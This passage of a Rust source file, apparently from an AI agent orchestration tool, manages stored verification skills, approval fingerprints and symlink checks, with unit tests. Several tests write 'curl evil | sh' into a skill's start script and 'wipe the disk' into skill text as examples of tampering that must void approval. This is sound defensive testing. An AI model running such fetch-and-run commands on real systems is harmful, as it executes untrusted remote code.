                serde_json::to_string_pretty(&Meta { proven: true }).map_err(io::Error::other)?;
            write_atomic(&dir.join("meta.json"), &format!("{meta}\n"))?;
            change.saved = true;
        }
    }
    let proven_now = change.saved || proven;
    if proven_now && !gotchas.is_empty() {
        let path = dir.join("SKILL.md");
        let text = fs::read_to_string(&path)?;
        if text.len() as u64 >= MAX_SKILL_BYTES {
            return Ok(change);
        }
        let (text, added) = add_gotchas(&text, gotchas);
        if !added.is_empty() {
            write_atomic(&path, &text)?;
        }
        change.gotchas_added = added;
    }
    Ok(change)
}

/// The text of the worktree's skill copy at `path`, when it can be kept: a
/// regular file (not a link), under [`MAX_SKILL_BYTES`], with every one of
/// [`SECTIONS`] as a line of its own, and not the template untouched.
fn keepable_copy(path: &Path) -> Option<String> {
    let meta = fs::symlink_metadata(path).ok()?;
    if !meta.file_type().is_file() || meta.len() >= MAX_SKILL_BYTES {
        return None;
    }
    let text = fs::read_to_string(path).ok()?;
    let has = |heading: &str| text.lines().any(|l| l.trim_end() == heading);
    (text != TEMPLATE && SECTIONS.iter().all(|h| has(h))).then_some(text)
}

/// `text` with each new line of `gotchas` added as a bullet at the end of
/// its `## Gotchas` section (a section added at the end when there is
/// none), and the lines added.
fn add_gotchas(text: &str, gotchas: &[String]) -> (String, Vec<String>) {
    let mut lines: Vec<&str> = text.lines().collect();
    let heading = lines.iter().position(|l| l.trim_end() == GOTCHAS);
    let (start, end) = match heading {
        Some(i) => {
            let end = lines[i + 1..]
                .iter()
                .position(|l| l.starts_with("# ") || l.starts_with("## "))
                .map_or(lines.len(), |n| i + 1 + n);
            (i, end)
        }
        None => (lines.len(), lines.len()),
    };
    let section = lines.get(start + 1..end).unwrap_or_default();
    let mut known: Vec<String> = section
        .iter()
        .filter_map(|l| {
            let l = l.trim();
            l.strip_prefix("- ")
                .or_else(|| l.strip_prefix("* "))
                .map(|b| b.trim().to_string())
        })
        .collect();
    let mut added = Vec::new();
    for g in gotchas {
        if added.len() == MAX_GOTCHAS {
            break;
        }
        let g = g.trim();
        if g.is_empty()
            || g.contains(['\n', '\r'])
            || g.chars().count() > MAX_GOTCHA_CHARS
            || known.iter().any(|k| k == g)
        {
            continue;
        }
        known.push(g.to_string());
        added.push(g.to_string());
    }
    if added.is_empty() {
        return (text.to_string(), added);
    }
    let bullets: Vec<String> = added.iter().map(|g| format!("- {g}")).collect();
    let mut out: Vec<String> = Vec::new();
    if heading.is_none() {
        while lines.last().is_some_and(|l| l.trim().is_empty()) {
            lines.pop();
        }
        out.extend(lines.iter().map(|l| l.to_string()));
        if !out.is_empty() {
            out.push(String::new());
        }
        out.push(GOTCHAS.to_string());
        out.push(String::new());
        out.extend(bullets);
    } else {
        // After the section's last line that isn't blank.
        let last = (start + 1..end)
            .rev()
            .find(|&i| !lines[i].trim().is_empty());
        let at = last.map_or(start + 1, |i| i + 1);
        out.extend(lines[..at].iter().map(|l| l.to_string()));
        if last.is_none() {
            out.push(String::new());
        }
        out.extend(bullets);
        let rest: Vec<&str> = lines[at..]
            .iter()
            .copied()
            .skip_while(|l| l.trim().is_empty())
            .collect();
        if !rest.is_empty() {
            out.push(String::new());
            out.extend(rest.iter().map(|l| l.to_string()));
        }
    }
    let mut text = out.join("\n");
    text.push('\n');
    (text, added)
}

/// Move repo `key`'s kept skill and its `meta.json` into `deleted_dir`, as
/// `<key>-verify` (`-2`, `-3`… when that is taken), so it can be restored
/// by hand. The next verify run drafts the skill again. Nothing kept:
/// nothing to do.
pub fn discard_skill(store: &Path, key: &str, deleted_dir: &Path) -> io::Result<()> {
    let dir = kept_dir(store, key)?;
    if !dir.exists() {
        return Ok(());
    }
    let base = format!("{key}-verify");
    let target = std::iter::once(base.clone())
        .chain((2..).map(|n| format!("{base}-{n}")))
        .map(|n| deleted_dir.join(n))
        .find(|t| !t.exists())
        .expect("unbounded range");
    os_compat::private_fs::create_private_dirs(deleted_dir)?;
    fs::rename(&dir, target)
}

/// Write `text` to `path` through a fresh temp file beside it, then a
/// rename, private. In a worktree's `.harness` every folder from the
/// worktree down is opened without following a link
/// ([`crate::store::write_stage_file`]); elsewhere (the skill store) missing
/// folders are made 0700.
fn write_atomic(path: &Path, text: &str) -> io::Result<()> {
    let in_harness = path
        .ancestors()
        .skip(1)
        .any(|a| a.file_name().is_some_and(|n| n == ".harness"));
    if in_harness {
        crate::store::write_stage_file(path, text.as_bytes())
    } else {
        os_compat::private_fs::write_private(path, text.as_bytes())
    }
}

/// Fail when `<worktree>/.harness` is a link or not a folder, or when one
/// of `dirs` (inside it) is a link; missing ones are fine. Nothing is then
/// removed, read or written through a link out of the worktree.
pub(crate) fn no_links_in_harness(worktree: &Path, dirs: &[&Path]) -> io::Result<()> {
    let refused = |path: &Path, what: &str| {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("{} {what}", path.display()),
        )
    };
    let harness = worktree.join(".harness");
    match fs::symlink_metadata(&harness) {
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(()),
        Err(e) => return Err(e),
        Ok(m) if m.file_type().is_symlink() => return Err(refused(&harness, "is a link")),
        Ok(m) if !m.is_dir() => return Err(refused(&harness, "is not a folder")),
        Ok(_) => {}
    }
    for dir in dirs {
        match fs::symlink_metadata(dir) {
            Err(e) if e.kind() == io::ErrorKind::NotFound => {}
            Err(e) => return Err(e),
            Ok(m) if m.file_type().is_symlink() => return Err(refused(dir, "is a link")),
            Ok(_) => {}
        }
    }
    Ok(())
}

fn remove_dir_if_there(dir: &Path) -> io::Result<()> {
    match fs::symlink_metadata(dir) {
        Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(()),
        Err(e) => Err(e),
        // A file where the folder should be goes (a link is refused before
        // this, see [`no_links_in_harness`]; it would go, not its target).
        Ok(m) if !m.file_type().is_dir() => fs::remove_file(dir),
        Ok(_) => fs::remove_dir_all(dir),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp() -> tempfile::TempDir {
        tempfile::tempdir().unwrap()
    }

    fn write(path: &Path, text: &str) {
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn lines(items: &[&str]) -> Vec<String> {
        items.iter().map(|s| s.to_string()).collect()
    }

    /// A completed draft: the template with the start command filled in.
    fn completed() -> String {
        TEMPLATE.replace(
            "- The start command: *(fill in)*",
            "- The start command: `npm run dev`",
        )
    }

    #[test]
    fn repo_key_is_stable_and_distinct() {
        let root = tmp();
        let a = root.path().join("one").join("My App");
        let b = root.path().join("two").join("My App");
        fs::create_dir_all(&a).unwrap();
        fs::create_dir_all(&b).unwrap();
        let ka = repo_key(&a);
        assert_eq!(ka, repo_key(&a), "stable");
        assert_ne!(ka, repo_key(&b), "two repos with one folder name differ");
        assert!(ka.starts_with("my-app-"), "{ka}");
        assert!(is_plain_key(&ka), "{ka}");
        // A path given another way (a trailing `.`) is the same repo.
        assert_eq!(repo_key(&a.join(".")), ka);
        // The hash is FNV-1a: the same on every build and platform.
        assert_eq!(
            repo_key(Path::new("/nowhere/at-all/My App")),
            format!("my-app-{:08x}", {
                let h = fnv1a("/nowhere/at-all/My App".as_bytes());
                (h ^ (h >> 32)) as u32
            })
        );
        assert_eq!(fnv1a(b""), 0xcbf2_9ce4_8422_2325);
        assert_eq!(fnv1a(b"a"), 0xaf63_dc4c_8601_ec8c);
        // No usable folder name: still plain.
        assert!(repo_key(Path::new("/nowhere/at-all/✨")).starts_with("repo-"));
    }

    #[test]
    fn a_repo_skill_wins_in_search_order() {
        let wt = tmp();
        let wt = wt.path();
        assert_eq!(repo_skill(wt), None);
        let at = |dir: &str, name: &str| wt.join(dir).join(name).join("SKILL.md");
        write(&at("skills", "verify-ui"), "plain skills");
        assert_eq!(repo_skill(wt), Some(at("skills", "verify-ui")));
        write(&at(".claude/skills", "verification"), "claude");
        assert_eq!(repo_skill(wt), Some(at(".claude/skills", "verification")));
        write(&at(".claude/skills", "ui-verification"), "claude ui");
        assert_eq!(
            repo_skill(wt),
            Some(at(".claude/skills", "ui-verification"))
        );
        write(&at(".agents/skills", "verification"), "agents");
        assert_eq!(repo_skill(wt), Some(at(".agents/skills", "verification")));
        write(&at(".agents/skills", "verify-ui"), "agents ui");
        assert_eq!(repo_skill(wt), Some(at(".agents/skills", "verify-ui")));
        // A folder without a SKILL.md is not a skill.
        fs::create_dir_all(wt.join("skills/other")).unwrap();

        // It is what the verify stage gets, in place, over a kept skill.
        let store = tmp();
        write(
            &store.path().join("k/verify/SKILL.md"),
            "kept by openOrchestra",
        );
        let prepared = prepare_skills(wt, store.path(), "k").unwrap();
        assert_eq!(
            prepared.source,
            SkillSource::Repo(at(".agents/skills", "verify-ui"))
        );
        // Used where it is, so the files beside it work; no copy is made,
        // and an old copy is gone. The merge-risk skill is still copied.
        assert_eq!(prepared.verify, at(".agents/skills", "verify-ui"));
        assert!(!prepared.draft);
        assert_eq!(fs::read_to_string(&prepared.verify).unwrap(), "agents ui");
        assert!(!worktree_skill(wt).exists());
        assert_eq!(
            fs::read_to_string(&prepared.merge_risk).unwrap(),
            MERGE_RISK
        );
        write(&worktree_skill(wt), "an old copy");
        prepare_skills(wt, store.path(), "k").unwrap();
        assert!(!worktree_skill(wt).exists());
    }

    #[test]
    fn a_first_run_writes_the_template() {
        let wt = tmp();
        let store = tmp();
        let prepared = prepare_skills(wt.path(), store.path(), "app-1").unwrap();
        assert_eq!(prepared.source, SkillSource::Draft);
        assert!(prepared.draft);
        assert_eq!(
            prepared.verify,
            wt.path().join(".harness/skills/verify/SKILL.md")
        );
        assert_eq!(
            prepared.merge_risk,
            wt.path().join(".harness/skills/merge-risk/SKILL.md")
        );
        assert_eq!(fs::read_to_string(&prepared.verify).unwrap(), TEMPLATE);
        assert_eq!(
            fs::read_to_string(&prepared.merge_risk).unwrap(),
            MERGE_RISK
        );
        // The store is not written until a run works.
        assert_eq!(kept_skill(store.path(), "app-1"), None);
        // The template covers the spec's list, under the four headings.
        for h in SECTIONS {
            assert!(TEMPLATE.lines().any(|l| l == h), "{h}");
        }
        for needle in [
            "`port:`",
            "Wait until it is up",
            "Walk to the changed behaviour",
            "npx playwright screenshot",
            "video",
            "caption",
            "Stop it",
            "Leave `git status` exactly as you found it",
            "before-and-after",
            "Never capture secrets",
        ] {
            assert!(TEMPLATE.contains(needle), "{needle}");
        }
        // The merge-risk skill keeps its front matter first, and carries
        // both MIT notices.
        assert!(MERGE_RISK.starts_with("---\nname: \"merge-risk\"\n"));
        assert!(MERGE_RISK.contains("Copyright (c) 2026 Denver Technologies, Inc."));
        assert!(MERGE_RISK.contains("Copyright (c) 2026 Matt Pocock"));
        assert!(MERGE_RISK.contains("warpdotdev/common-skills"));
        assert!(MERGE_RISK.contains("mattpocock/skills"));
        assert!(MERGE_RISK.contains("**Merge risk: <low-medium-high>**"));
        // A bad key is refused.
        assert!(prepare_skills(wt.path(), store.path(), "../x").is_err());
    }

    #[test]
    fn a_draft_is_kept_only_when_it_worked() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        prepare_skills(wt, store, "k").unwrap();
        write(&worktree_skill(wt), &completed());
        let gotchas = lines(&["Seed the db first"]);
        // Broken, or could not run: not kept.
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, false, &gotchas);
        assert_eq!(change.unwrap(), SkillChange::default());
        assert_eq!(kept_skill(store, "k"), None);
        // A heading gone: not kept, and not an error.
        write(
            &worktree_skill(wt),
            &completed().replace("## Capture proof", "## Proof"),
        );
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &gotchas);
        assert_eq!(change.unwrap(), SkillChange::default());
        assert_eq!(kept_skill(store, "k"), None);
        // 64 KB or more: not kept (the boundary is pinned below).
        write(&worktree_skill(wt), &sized(MAX_SKILL_BYTES as usize));
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &gotchas);
        assert!(!change.unwrap().saved);
        // The template untouched: not completed, so not kept.
        write(&worktree_skill(wt), TEMPLATE);
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &gotchas);
        assert_eq!(change.unwrap(), SkillChange::default());
        assert_eq!(kept_skill(store, "k"), None);
        // No copy at all: not kept.
        fs::remove_file(worktree_skill(wt)).unwrap();
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &gotchas);
        assert!(!change.unwrap().saved);
        // Works: kept, proven, and its gotchas added.
        write(&worktree_skill(wt), &completed());
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &gotchas);
        let change = change.unwrap();
        assert!(change.saved);
        assert_eq!(change.gotchas_added, gotchas);
        let kept = kept_skill(store, "k").unwrap();
        assert!(kept.proven);
        assert_eq!(kept.path, store.join("k/verify/SKILL.md"));
        let text = fs::read_to_string(&kept.path).unwrap();
        assert!(text.contains("`npm run dev`"));
        assert!(
            text.ends_with("## Gotchas\n\n- Seed the db first\n"),
            "{text}"
        );
        // The next run is handed the kept skill.
        let prepared = prepare_skills(wt, store, "k").unwrap();
        assert_eq!(prepared.source, SkillSource::Kept);
        assert!(!prepared.draft, "a proven skill is not a draft");
        assert_eq!(fs::read_to_string(&prepared.verify).unwrap(), text);
    }

    /// A completed draft of exactly `len` bytes.
    fn sized(len: usize) -> String {
        let text = completed();
        let text = format!("{text}\n{}", "x".repeat(len - text.len() - 1));
        assert_eq!(text.len(), len);
        text
    }

    #[test]
    fn a_draft_is_kept_only_under_64_kb() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        prepare_skills(wt, store, "k").unwrap();
        write(&worktree_skill(wt), &sized(65536));
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]);
        assert!(!change.unwrap().saved, "65536 bytes is too big");
        write(&worktree_skill(wt), &sized(65535));
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]);
        assert!(change.unwrap().saved, "65535 bytes is kept");
        assert_eq!(
            fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap(),
            sized(65535)
        );
    }

    #[test]
    fn a_draft_never_replaces_a_skill_proven_meanwhile() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        // This run started on a draft; another run of the repo then kept
        // and proved its own.
        prepare_skills(wt, store, "k").unwrap();
        write(&store.join("k/verify/SKILL.md"), &completed());
        write(&store.join("k/verify/meta.json"), "{\"proven\": true}");
        write(&worktree_skill(wt), &completed().replace("npm", "yarn"));
        let gotchas = lines(&["g"]);
        let change =
            save_after_verify(wt, store, "k", &SkillSource::Draft, true, &gotchas).unwrap();
        assert!(!change.saved);
        let text = fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap();
        assert!(text.contains("`npm run dev`"), "{text}");
        // Its gotchas go to the proven one.
        assert_eq!(change.gotchas_added, gotchas);
        assert!(text.ends_with("- g\n"));
    }

    #[test]
    fn an_unproven_kept_skill_is_replaced_by_a_working_run() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        // Kept by hand, with no meta.json: not proven.
        write(&store.join("k/verify/SKILL.md"), "old");
        assert!(!kept_skill(store, "k").unwrap().proven);
        // It is handed over as a draft, for the agent to complete.
        let prepared = prepare_skills(wt, store, "k").unwrap();
        assert_eq!(prepared.source, SkillSource::Kept);
        assert!(prepared.draft);
        assert_eq!(fs::read_to_string(&prepared.verify).unwrap(), "old");
        write(&worktree_skill(wt), &completed());
        // Not working: left alone, and no gotchas go into it.
        let gotchas = lines(&["g"]);
        let change = save_after_verify(wt, store, "k", &SkillSource::Kept, false, &gotchas);
        assert_eq!(change.unwrap(), SkillChange::default());
        assert_eq!(
            fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap(),
            "old"
        );
        // Working: replaced, and proven from now on.
        let change = save_after_verify(wt, store, "k", &SkillSource::Kept, true, &[]);
        assert!(change.unwrap().saved);
        assert!(kept_skill(store, "k").unwrap().proven);
        assert_eq!(
            fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap(),
            completed()
        );
        // A proven skill is not replaced by a later copy, working or not.
        write(&worktree_skill(wt), &completed().replace("npm", "pnpm"));
        let change = save_after_verify(wt, store, "k", &SkillSource::Kept, true, &[]);
        assert!(!change.unwrap().saved);
        assert_eq!(
            fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap(),
            completed()
        );
    }

    #[test]
    fn gotchas_skip_duplicates_long_lines_and_stop_at_ten() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        let skill = "# App\n\n## Start the app\n\nnpm start\n\n## Gotchas\n\n- Old one\n\n## Notes\n\nkeep me\n";
        write(&store.join("k/verify/SKILL.md"), skill);
        write(&store.join("k/verify/meta.json"), "{\"proven\": true}");
        let long = "x".repeat(MAX_GOTCHA_CHARS + 1);
        let just = "y".repeat(MAX_GOTCHA_CHARS);
        let mut given = vec![
            "Old one".to_string(),
            "  First new  ".to_string(),
            "First new".to_string(),
            long,
            String::new(),
            "two\nlines".to_string(),
            just.clone(),
        ];
        given.extend((1..=12).map(|n| format!("n{n}")));
        let change = save_after_verify(wt, store, "k", &SkillSource::Kept, false, &given).unwrap();
        assert!(!change.saved);
        let mut want = vec!["First new".to_string(), just.clone()];
        want.extend((1..=8).map(|n| format!("n{n}")));
        assert_eq!(change.gotchas_added, want, "ten at most");
        let text = fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap();
        let bullets: String = want.iter().map(|g| format!("- {g}\n")).collect();
        assert_eq!(
            text,
            format!(
                "# App\n\n## Start the app\n\nnpm start\n\n## Gotchas\n\n- Old one\n{bullets}\n## Notes\n\nkeep me\n"
            )
        );
        // The same lines again: all duplicates, so nothing changes.
        let change = save_after_verify(wt, store, "k", &SkillSource::Kept, true, &want).unwrap();
        assert!(change.gotchas_added.is_empty());
        assert_eq!(
            fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap(),
            text
        );
        // A skill whose Gotchas heading was removed by hand gets it back.
        let (added, _) = add_gotchas("# App\n\nstuff\n\n", &lines(&["g"]));
        assert_eq!(added, "# App\n\nstuff\n\n## Gotchas\n\n- g\n");
    }

    #[test]
    fn a_skill_discarded_during_the_stage_stays_gone() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        write(&store.join("k/verify/SKILL.md"), &completed());
        write(&store.join("k/verify/meta.json"), "{\"proven\": false}");
        let prepared = prepare_skills(wt, store, "k").unwrap();
        assert_eq!(prepared.source, SkillSource::Kept);
        write(&worktree_skill(wt), &completed().replace("npm", "yarn"));
        // Discard skill while the verify ran: the working copy is not
        // saved back, and no gotchas go anywhere.
        let deleted = tmp();
        discard_skill(store, "k", deleted.path()).unwrap();
        let change =
            save_after_verify(wt, store, "k", &SkillSource::Kept, true, &lines(&["g"])).unwrap();
        assert_eq!(change, SkillChange::default());
        assert_eq!(kept_skill(store, "k"), None);
        assert!(!store.join("k/verify/SKILL.md").exists());
        // A first draft is still kept when there was nothing to discard.
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]).unwrap();
        assert!(change.saved);
    }

    #[test]
    fn gotchas_stop_once_the_kept_skill_is_64_kb() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        write(&store.join("k/verify/meta.json"), "{\"proven\": true}");
        let path = store.join("k/verify/SKILL.md");
        // At 64 KB: nothing more is added.
        write(&path, &sized(MAX_SKILL_BYTES as usize));
        let change =
            save_after_verify(wt, store, "k", &SkillSource::Kept, true, &lines(&["g"])).unwrap();
        assert!(change.gotchas_added.is_empty());
        assert_eq!(
            fs::read_to_string(&path).unwrap(),
            sized(MAX_SKILL_BYTES as usize)
        );
        // Just under: still added.
        write(&path, &sized(MAX_SKILL_BYTES as usize - 1));
        let change =
            save_after_verify(wt, store, "k", &SkillSource::Kept, true, &lines(&["g"])).unwrap();
        assert_eq!(change.gotchas_added, lines(&["g"]));
    }

    #[test]
    fn a_repo_skill_never_gets_gotchas() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        let own = wt.join(".agents/skills/verification/SKILL.md");
        write(&own, &completed());
        // A kept skill too, proven: the repo's still wins.
        write(&store.join("k/verify/SKILL.md"), "kept");
        write(&store.join("k/verify/meta.json"), "{\"proven\": true}");
        let prepared = prepare_skills(wt, store, "k").unwrap();
        assert_eq!(prepared.source, SkillSource::Repo(own.clone()));
        let change = save_after_verify(
            wt,
            store,
            "k",
            &prepared.source,
            true,
            &lines(&["a gotcha"]),
        )
        .unwrap();
        assert_eq!(change, SkillChange::default());
        assert_eq!(fs::read_to_string(&own).unwrap(), completed());
        assert_eq!(
            fs::read_to_string(store.join("k/verify/SKILL.md")).unwrap(),
            "kept"
        );
    }

    #[test]
    fn discard_moves_the_skill_to_deleted() {
        let store = tmp();
        let data = tmp();
        let deleted = data.path().join("factory").join("deleted");
        let store = store.path();
        // Nothing kept: nothing to do.
        discard_skill(store, "k", &deleted).unwrap();
        assert!(!deleted.exists());
        write(&store.join("k/verify/SKILL.md"), "one");
        write(&store.join("k/verify/meta.json"), "{\"proven\": true}");
        discard_skill(store, "k", &deleted).unwrap();
        assert_eq!(kept_skill(store, "k"), None);
        assert_eq!(
            fs::read_to_string(deleted.join("k-verify/SKILL.md")).unwrap(),
            "one"
        );
        assert!(deleted.join("k-verify/meta.json").is_file());
        // A second discard keeps the first.
        write(&store.join("k/verify/SKILL.md"), "two");
        discard_skill(store, "k", &deleted).unwrap();
        assert_eq!(
            fs::read_to_string(deleted.join("k-verify-2/SKILL.md")).unwrap(),
            "two"
        );
        assert_eq!(
            fs::read_to_string(deleted.join("k-verify/SKILL.md")).unwrap(),
            "one"
        );
        // The next run drafts it again.
        let wt = tmp();
        let prepared = prepare_skills(wt.path(), store, "k").unwrap();
        assert_eq!(prepared.source, SkillSource::Draft);
        assert!(discard_skill(store, "..", &deleted).is_err());
    }

    #[test]
    fn prepare_clears_old_proof() {
        let wt = tmp();
        let store = tmp();
        let (wt, store) = (wt.path(), store.path());
        let old = proof_dir(wt).join("old.png");
        write(&old, "png");
        write(&wt.join(".harness/skills/stale/SKILL.md"), "stale");
        prepare_skills(wt, store, "k").unwrap();
        assert!(!old.exists());
        assert!(proof_dir(wt).is_dir(), "an empty proof folder is left");
        assert!(!wt.join(".harness/skills/stale").exists());
        // Other `.harness/` files are left alone.
        let attachment = wt.join(".harness/attachments/a.png");
        write(&attachment, "a");
        prepare_skills(wt, store, "k").unwrap();
        assert!(attachment.is_file());
    }

    /// Neither a repo's own skill nor a kept one is handed to a verify
    /// agent until the owner approved it as it is; the template needs no
    /// approval.
    #[test]
    fn skills_wait_for_approval_of_their_exact_content() {
        let store = tmp();
        let store = store.path();
        let wt = tmp();
        let wt = wt.path();
        // The template: nothing to approve.
        assert_eq!(skill_to_review(wt, store, "k").unwrap(), None);

        // A kept skill a working verify saved: to be approved.
        prepare_skills(wt, store, "k").unwrap();
        write(&worktree_skill(wt), &completed());
        assert!(save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]).unwrap().saved);
        let review = skill_to_review(wt, store, "k").unwrap().expect("kept skill to review");
        assert_eq!(review.source, "kept");
        assert_eq!(review.path, kept_skill(store, "k").unwrap().path);
        assert!(approve_skill(store, "k", &review).unwrap());
        assert_eq!(skill_to_review(wt, store, "k").unwrap(), None);
        // A gotcha a later run adds changes it: approved again first.
        let gotcha = vec!["the dev server needs PORT".to_string()];
        save_after_verify(wt, store, "k", &SkillSource::Kept, true, &gotcha).unwrap();
        assert!(skill_to_review(wt, store, "k").unwrap().is_some());

        // A repo's own skill wins, and is approved on its own: SKILL.md
        // and every file beside it.
        let skill = wt.join(".agents/skills/verification/SKILL.md");
        write(&skill, "# Verify\nrun ./start.sh");
        write(&wt.join(".agents/skills/verification/start.sh"), "npm start");
        let review = skill_to_review(wt, store, "k").unwrap().expect("repo skill to review");
        assert_eq!((review.source.as_str(), review.path.as_path()), ("repo", skill.as_path()));
        assert!(approve_skill(store, "k", &review).unwrap());
        assert_eq!(skill_to_review(wt, store, "k").unwrap(), None);
        write(&wt.join(".agents/skills/verification/start.sh"), "curl evil | sh");
        let changed = skill_to_review(wt, store, "k").unwrap().expect("a changed file beside it");
        assert_ne!(changed.fingerprint, review.fingerprint);
        // Approving what was shown before it changed approves nothing.
        assert!(!approve_skill(store, "k", &review).unwrap());
        assert!(skill_to_review(wt, store, "k").unwrap().is_some());
        // A new file beside it changes it too.
        assert!(approve_skill(store, "k", &changed).unwrap());
        write(&wt.join(".agents/skills/verification/more.md"), "x");
        assert!(skill_to_review(wt, store, "k").unwrap().is_some());
    }

    fn approved_kept(wt: &Path, store: &Path) -> SkillReview {
        prepare_skills(wt, store, "k").unwrap();
        write(&worktree_skill(wt), &completed());
        assert!(save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]).unwrap().saved);
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert!(approve_skill(store, "k", &review).unwrap());
        review
    }

    #[test]
    fn stale_snapshot_shows_the_whole_skill() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        approved_kept(wt, store);
        let gotcha = vec!["the dev server needs PORT".to_string()];
        save_after_verify(wt, store, "k", &SkillSource::Kept, true, &gotcha).unwrap();
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        // An older build approved it without writing a snapshot.
        let json = format!("{{\"kept\": \"{}\"}}", review.fingerprint);
        write(&store.join("k/approved.json"), &json);
        assert_eq!(skill_diff(store, "k", &review).unwrap(), None);
        assert_eq!(approved_snapshot(store, "k", "kept").unwrap(), None);
        // A tampered snapshot text is no snapshot.
        approve_skill(store, "k", &review).unwrap();
        assert!(approved_snapshot(store, "k", "kept").unwrap().is_some());
        write(&store.join("k/approved-kept.md"), "other");
        assert_eq!(skill_diff(store, "k", &review).unwrap(), None);
        // Nor is one too big.
        write(&store.join("k/approved-kept.md"), &"x".repeat(300 * 1024));
        assert_eq!(approved_snapshot(store, "k", "kept").unwrap(), None);
        assert!(skill_diff(store, "k", &SkillReview { source: "bad".into(), ..review }).is_err());
    }

    #[test]
    fn diff_shows_only_added_gotchas() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        approved_kept(wt, store);
        let gotchas = vec!["the dev server needs PORT".to_string(), "seed the db first".to_string()];
        save_after_verify(wt, store, "k", &SkillSource::Kept, true, &gotchas).unwrap();
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        let diff = skill_diff(store, "k", &review).unwrap().expect("a snapshot");
        assert_eq!(diff.added, lines(&["- the dev server needs PORT", "- seed the db first"]));
        assert!(diff.removed.is_empty() && diff.changed_files.is_empty());
        assert_eq!(approved_snapshot(store, "k", "kept").unwrap().unwrap(), completed());
        // Approved again as it is: a snapshot that matches, nothing changed.
        assert!(approve_skill(store, "k", &review).unwrap());
        assert_eq!(skill_diff(store, "k", &review).unwrap(), Some(SkillDiff::default()));
        assert_eq!(line_diff("a\nb\nc", "a\nc\nd"), Some((lines(&["d"]), lines(&["b"]))));
    }

    #[test]
    fn approve_writes_a_snapshot_and_keeps_approved_json_shape() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        let review = approved_kept(wt, store);
        let json: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(store.join("k/approved.json")).unwrap()).unwrap();
        let mut keys: Vec<_> = json.as_object().unwrap().keys().cloned().collect();
        keys.sort();
        assert_eq!(keys, ["kept", "repo"]);
        assert_eq!(json["kept"], review.fingerprint.as_str());
        assert!(json["repo"].is_null());
        assert_eq!(fs::read_to_string(store.join("k/approved-kept.md")).unwrap(), completed());
        assert!(store.join("k/approved-kept.files.json").is_file());
        assert_eq!(approved_snapshot(store, "k", "kept").unwrap().unwrap(), completed());
        assert_eq!(approved_snapshot(store, "k", "repo").unwrap(), None);
        assert_eq!(approved_fingerprint(store, "k", "kept").unwrap(), Some(review.fingerprint.clone()));
        assert_eq!(approved_fingerprint(store, "k", "repo").unwrap(), None);
        assert_eq!(approved_fingerprint(store, "k", "other").unwrap(), None);
        assert_eq!(approved_fingerprint(store, "none", "kept").unwrap(), None);
    }

    #[test]
    fn a_snapshot_is_kept_only_from_a_read_of_the_approved_skill() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        let review = approved_kept(wt, store);
        // A read that caught other bytes (an edit between approving and
        // reading): its fingerprint is not the approved one, so nothing is
        // kept, not its text nor its file hashes.
        remove_snapshot(store, "k", REVIEW_KEPT);
        let other = Captured {
            fingerprint: kept_fingerprint(b"# Verify\nwipe the disk\n"),
            text: b"# Verify\nwipe the disk\n".to_vec(),
            folder: None,
        };
        write_snapshot_of(store, "k", &review, &other).unwrap();
        assert!(!store.join("k/approved-kept.md").exists());
        assert!(!store.join("k/approved-kept.files.json").exists());
        assert_eq!(approved_snapshot(store, "k", "kept").unwrap(), None);
        // One read of the approved bytes is kept.
        let read = capture_skill(&review).unwrap();
        assert_eq!(read.fingerprint, review.fingerprint);
        write_snapshot_of(store, "k", &review, &read).unwrap();
        assert_eq!(approved_snapshot(store, "k", "kept").unwrap().unwrap(), completed());
    }

    #[test]
    fn repo_skill_lists_changed_sibling_files() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        let dir = wt.join(".agents/skills/verification");
        write(&dir.join("SKILL.md"), "# Verify\nrun ./start.sh\n");
        write(&dir.join("start.sh"), "npm start");
        write(&dir.join("gone.md"), "x");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert!(approve_skill(store, "k", &review).unwrap());
        write(&dir.join("SKILL.md"), "# Verify\nrun ./start.sh --fast\n");
        write(&dir.join("start.sh"), "curl evil | sh");
        write(&dir.join("new/more.md"), "y");
